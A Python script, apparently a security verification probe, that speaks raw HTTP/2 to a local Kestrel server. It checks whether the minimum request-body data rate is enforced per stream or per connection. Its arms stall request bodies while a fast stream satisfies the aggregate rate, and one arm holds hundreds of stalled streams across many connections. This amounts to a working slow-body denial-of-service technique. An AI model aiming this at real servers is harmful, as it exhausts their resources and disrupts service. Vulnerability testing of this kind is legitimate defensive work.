#!/usr/bin/env python3
"""H20 round-1 inert loopback probe: raw HTTP/2 (h2c, prior knowledge) minimum request-body data rate.

Question: on the shipped 10.0.16 / 11.0.1 Kestrel, is MinRequestBodyDataRate (default 240 B/s, 5 s grace)
enforced per stream, or is it a connection-wide aggregate that one fast stream can satisfy while another
request body stalls forever (the condition public issue dotnet/aspnetcore#68769 / CVE-2026-133296 describe)?

Arms (fresh TCP connection per arm, same app process, default product limits):
  A0_benign           one stream, complete 1 KiB body -> response, no error.
  A1_stall_alone      one stream, 1 data byte, then silence -> expect the server to abort (rate timeout).
  A2_stall_plus_fast  stream 1 stalls (1 byte); stream 3 streams 512 B / 400 ms (1280 B/s aggregate).
                      vulnerable-aggregate -> stall never aborted for 25 s; per-stream-fixed -> abort.
  A3_both_flow        both streams trickle 512 B / 400 ms then END_STREAM -> both complete, no abort.
  A4_reverse          roles swapped in A2 (stall on the later stream).
  A5_recovery         after A2, a fresh complete request on the same connection (if still alive).

Stdlib only. Loopback only. No secrets, no external targets, no persistence.
"""
import argparse
import json
import socket
import struct
import time
import select
import http.client

PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
FRAME_DATA, FRAME_HEADERS, FRAME_RST, FRAME_SETTINGS = 0, 1, 3, 4
FRAME_PING, FRAME_GOAWAY, FRAME_WINDOW_UPDATE = 6, 7, 8
FLAG_ACK, FLAG_END_STREAM, FLAG_END_HEADERS = 0x1, 0x1, 0x4
MAX_FRAME = 16384


def now():
    return time.time()


def frame(ftype, flags, sid, payload):
    return struct.pack(">I", len(payload))[1:] + bytes([ftype, flags]) + struct.pack(">I", sid & 0x7FFFFFFF) + payload


def headers_block(path):
    # HPACK: indexed :method POST (static 3), indexed :scheme http (static 6),
    # literal-without-index :path (name static 4), literal-without-index :authority (name static 1).
    b = bytearray()
    b.append(0x83)  # :method POST
    b.append(0x86)  # :scheme http
    b.append(0x04)
    b.append(len(path))
    b += path.encode()
    b.append(0x01)
    b.append(9)
    b += b"localhost"
    return bytes(b)


class ConnClosed(Exception):
    pass


class Conn:
    def __init__(self, port, timeout=10):
        self.s = socket.create_connection(("127.0.0.1", port), timeout=timeout)
        self.s.setblocking(False)
        self.buf = b""
        self.t0 = now()
        self.s.sendall(PREFACE + frame(FRAME_SETTINGS, 0, 0, b""))
        deadline = now() + timeout
        got = False
        while now() < deadline and not got:
            f = self.recv_frame(deadline - now())
            if f is not None and f["type"] == FRAME_SETTINGS and not (f["flags"] & FLAG_ACK):
                got = True
                self.s.sendall(frame(FRAME_SETTINGS, FLAG_ACK, 0, b""))
        if not got:
            raise ConnClosed("no server settings")

    def recv_frame(self, timeout):
        deadline = now() + max(timeout, 0.0)
        while len(self.buf) < 9:
            remain = deadline - now()
            if remain <= 0:
                return None
            r, _, _ = select.select([self.s], [], [], remain)
            if not r:
                return None
            try:
                chunk = self.s.recv(65536)
            except BlockingIOError:
                continue
            if not chunk:
                raise ConnClosed("eof")
            self.buf += chunk
        length = (self.buf[0] << 16) | (self.buf[1] << 8) | self.buf[2]
        total = 9 + length
        while len(self.buf) < total:
            remain = deadline - now()
            if remain <= 0:
                return None
            r, _, _ = select.select([self.s], [], [], remain)
            if not r:
                return None
            try:
                chunk = self.s.recv(65536)
            except BlockingIOError:
                continue
            if not chunk:
                raise ConnClosed("eof")
            self.buf += chunk
        ftype = self.buf[3]
        flags = self.buf[4]
        sid = struct.unpack(">I", self.buf[5:9])[0] & 0x7FFFFFFF
        payload = self.buf[9:total]
        self.buf = self.buf[total:]
        return {"type": ftype, "flags": flags, "sid": sid, "payload": payload}

    def open_stream(self, sid, path="/body"):
        self.s.sendall(frame(FRAME_HEADERS, FLAG_END_HEADERS, sid, headers_block(path)))

    def data(self, sid, payload, end_stream=False):
        flags = FLAG_END_STREAM if end_stream else 0
        off = 0
        if not payload:
            self.s.sendall(frame(FRAME_DATA, flags, sid, b""))
            return
        while off < len(payload):
            chunk = payload[off:off + MAX_FRAME]
            last = off + len(chunk) >= len(payload)
            self.s.sendall(frame(FRAME_DATA, flags if last else 0, sid, chunk))
            off += len(chunk)

    def ping(self, opaque):
        self.s.sendall(frame(FRAME_PING, 0, 0, opaque))

    def pump(self, seconds, events, ping_every=2.0):
        """Read frames for `seconds`; append normalised events; return on GOAWAY/close."""
        end = now() + seconds
        next_ping = now() + ping_every
        seq = len(events)
        try:
            while now() < end:
                f = self.recv_frame(min(0.2, max(0.01, end - now())))
                if f is None:
                    if now() >= next_ping:
                        self.ping(struct.pack(">Q", seq))
                        next_ping = now() + ping_every
                    continue
                ev = {"t": round(now() - self.t0, 3), "type": f["type"], "flags": f["flags"],
                      "sid": f["sid"], "len": len(f["payload"])}
                if f["type"] == FRAME_GOAWAY and len(f["payload"]) >= 8:
                    ev["error"] = struct.unpack(">I", f["payload"][4:8])[0]
                if f["type"] == FRAME_RST and len(f["payload"]) >= 4:
                    ev["error"] = struct.unpack(">I", f["payload"][:4])[0]
                if f["type"] == FRAME_PING and (f["flags"] & FLAG_ACK):
                    ev["ping_ack"] = True
                events.append(ev)
                if f["type"] == FRAME_GOAWAY:
                    return "goaway"
        except ConnClosed as e:
            events.append({"t": round(now() - self.t0, 3), "event": "conn_closed", "why": str(e)})
            return "closed"
        return "timeout"


def summarize(events):
    goaway = next((e for e in events if e.get("type") == FRAME_GOAWAY or "error" in e and e.get("type") == FRAME_GOAWAY), None)
    rsts = [e for e in events if e.get("type") == FRAME_RST]
    closed = [e for e in events if e.get("event") == "conn_closed"]
    return {
        "goaway": goaway,
        "rstd": [(e.get("sid"), e.get("error"), e.get("t")) for e in rsts],
        "conn_closed": closed[0]["t"] if closed else None,
        "data_frames": sum(1 for e in events if e.get("type") == FRAME_DATA),
        "headers_frames": sum(1 for e in events if e.get("type") == FRAME_HEADERS),
        "window_updates": sum(1 for e in events if e.get("type") == FRAME_WINDOW_UPDATE),
        "ping_acks": sum(1 for e in events if e.get("ping_ack")),
    }


def h1_stats(port):
    try:
        c = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
        c.request("GET", "/stats")
        return json.loads(c.getresponse().read().decode())
    except Exception as e:  # noqa: BLE001
        return {"error": type(e).__name__}


def arm_a0_benign(port, log):
    c = Conn(port)
    c.open_stream(1)
    c.data(1, b"B" * 1024, end_stream=True)
    ev = []
    status = c.pump(3.0, ev, ping_every=1.0)
    log({"arm": "A0_benign", "status": status, **summarize(ev)})
    c.s.close()


def arm_a1_stall_alone(port, log):
    c = Conn(port)
    c.open_stream(1)
    c.data(1, b"A")
    ev = []
    t_start = now()
    status = c.pump(16.0, ev, ping_every=2.0)
    log({"arm": "A1_stall_alone", "status": status, "stall_observed_s": round(now() - t_start, 2),
         **summarize(ev)})
    c.s.close()


def run_evasion(port, stall_sid, fast_sid, seconds, log, arm):
    c = Conn(port)
    # Client-initiated stream ids must open in ascending order (RFC 9113 5.1.1).
    # Roles are assigned after both HEADERS are on the wire.
    c.open_stream(1)
    c.open_stream(3)
    c.data(stall_sid, b"S")  # one byte then never more
    ev = []
    t0 = now()
    ticks = int(seconds / 0.4)
    aborted_at = None
    next_tick = now()
    fast_bytes = 0
    for i in range(ticks):
        c.data(fast_sid, b"F" * 512)
        fast_bytes += 512
        # Drain any pending server frames while the fast stream trickles.
        while True:
            f = c.recv_frame(0.01)
            if f is None:
                break
            ev.append({"t": round(now() - t0, 3), "type": f["type"], "flags": f["flags"],
                       "sid": f["sid"], "len": len(f["payload"])})
            if f["type"] == FRAME_GOAWAY:
                aborted_at = round(now() - t0, 3)
                break
            if f["type"] == FRAME_RST:
                aborted_at = round(now() - t0, 3)
                break
        if aborted_at is not None:
            break
        if i % 10 == 0:
            try:
                c.ping(b"EVASION1")
            except OSError:
                aborted_at = round(now() - t0, 3)
                break
        next_tick += 0.4
        delay = next_tick - now()
        if delay > 0:
            time.sleep(delay)
    if aborted_at is None:
        status = c.pump(2.0, ev, ping_every=1.0)
    else:
        status = "aborted"
    log({"arm": arm, "status": status, "aborted_at_s": aborted_at,
         "stall_bytes_sent": 1, "fast_bytes_sent": fast_bytes,
         "fast_rate_Bps": round(ticks * 512 / max(0.001, now() - t0), 1),
         **summarize(ev)})
    return c


def arm_a2_stall_plus_fast(port, log):
    c = run_evasion(port, stall_sid=1, fast_sid=3, seconds=45.0, log=log, arm="A2_stall_plus_fast")
    # A5 recovery on the same connection: complete request on a fresh stream, if the connection is alive.
    ev = []
    try:
        c.open_stream(5)
        c.data(5, b"R" * 512, end_stream=True)
        status = c.pump(3.0, ev, ping_every=1.0)
        log({"arm": "A5_recovery_same_conn", "status": status, **summarize(ev)})
    except (OSError, ConnClosed) as e:
        log({"arm": "A5_recovery_same_conn", "status": "conn_unusable", "why": type(e).__name__})
    c.s.close()


def arm_a4_reverse(port, log):
    c = run_evasion(port, stall_sid=3, fast_sid=1, seconds=20.0, log=log, arm="A4_reverse")
    c.s.close()


def arm_a6_hold_many(port, log, connections=20, stalled_per_conn=20, seconds=20.0):
    """Many connections, each with N stalled bodies + one fast stream that satisfies the aggregate rate.
    Measures server-side resource growth (RSS / threads) and that /stats stays responsive."""
    h1 = port + 1
    before = h1_stats(h1)
    conns = []
    for _ in range(connections):
        try:
            c = Conn(port)
            for i in range(stalled_per_conn):
                sid = 1 + 2 * i
                c.open_stream(sid)
                c.data(sid, b"M")  # one byte, then stall
            fast_sid = 1 + 2 * stalled_per_conn
            c.open_stream(fast_sid)
            conns.append((c, fast_sid))
        except Exception:  # noqa: BLE001
            break
    t0 = now()
    next_tick = t0
    ticks = int(seconds / 0.4)
    for _ in range(ticks):
        for (c, fs) in conns:
            try:
                c.data(fs, b"H" * 512)
            except OSError:
                pass
        next_tick += 0.4
        delay = next_tick - now()
        if delay > 0:
            time.sleep(delay)
    during = h1_stats(h1)
    log({"arm": "A6_hold_many", "connections": len(conns), "stalled_per_conn": stalled_per_conn,
         "stalled_total": len(conns) * stalled_per_conn, "fast_streams": len(conns),
         "duration_s": round(now() - t0, 2), "stats_before": before, "stats_during": during})
    for (c, _fs) in conns:
        try:
            c.s.close()
        except OSError:
            pass
    time.sleep(1.0)
    log({"arm": "A6_hold_many", "phase": "after_close", "stats_after": h1_stats(h1)})


def arm_a3_both_flow(port, log):
    c = Conn(port)
    c.open_stream(1)
    c.open_stream(3)
    ev = []
    t0 = now()
    for i in range(10):
        c.data(1, b"P" * 512)
        c.data(3, b"Q" * 512)
        c.pump(0.4, ev, ping_every=2.0)
    c.data(1, b"", end_stream=True)
    c.data(3, b"", end_stream=True)
    status = c.pump(3.0, ev, ping_every=1.0)
    log({"arm": "A3_both_flow", "status": status, "duration_s": round(now() - t0, 2), **summarize(ev)})
    c.s.close()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, required=True)
    ap.add_argument("--label", required=True)
    ap.add_argument("--out", required=True)
    args = ap.parse_args()

    h1_port = args.port + 1
    records = []

    def log(obj):
        obj = dict(obj)
        obj["label"] = args.label
        obj["ts"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
        records.append(obj)
        print("PROBE " + json.dumps(obj, sort_keys=True), flush=True)

    log({"arm": "meta", "phase": "start", "h2_port": args.port, "h1_port": h1_port,
         "stats_baseline": h1_stats(h1_port)})

    for name, fn in [
        ("A0_benign", arm_a0_benign),
        ("A1_stall_alone", arm_a1_stall_alone),
        ("A2_stall_plus_fast", arm_a2_stall_plus_fast),
        ("A3_both_flow", arm_a3_both_flow),
        ("A4_reverse", arm_a4_reverse),
        ("A6_hold_many", arm_a6_hold_many),
    ]:
        try:
            fn(args.port, log)
        except Exception as e:  # noqa: BLE001
            log({"arm": name, "status": "probe_exception", "why": type(e).__name__, "detail": str(e)})

    log({"arm": "meta", "phase": "done", "stats_final": h1_stats(h1_port)})

    with open(args.out, "w") as f:
        for r in records:
            f.write(json.dumps(r, sort_keys=True) + "\n")
    print("PROBE wrote " + args.out, flush=True)


if __name__ == "__main__":
    main()
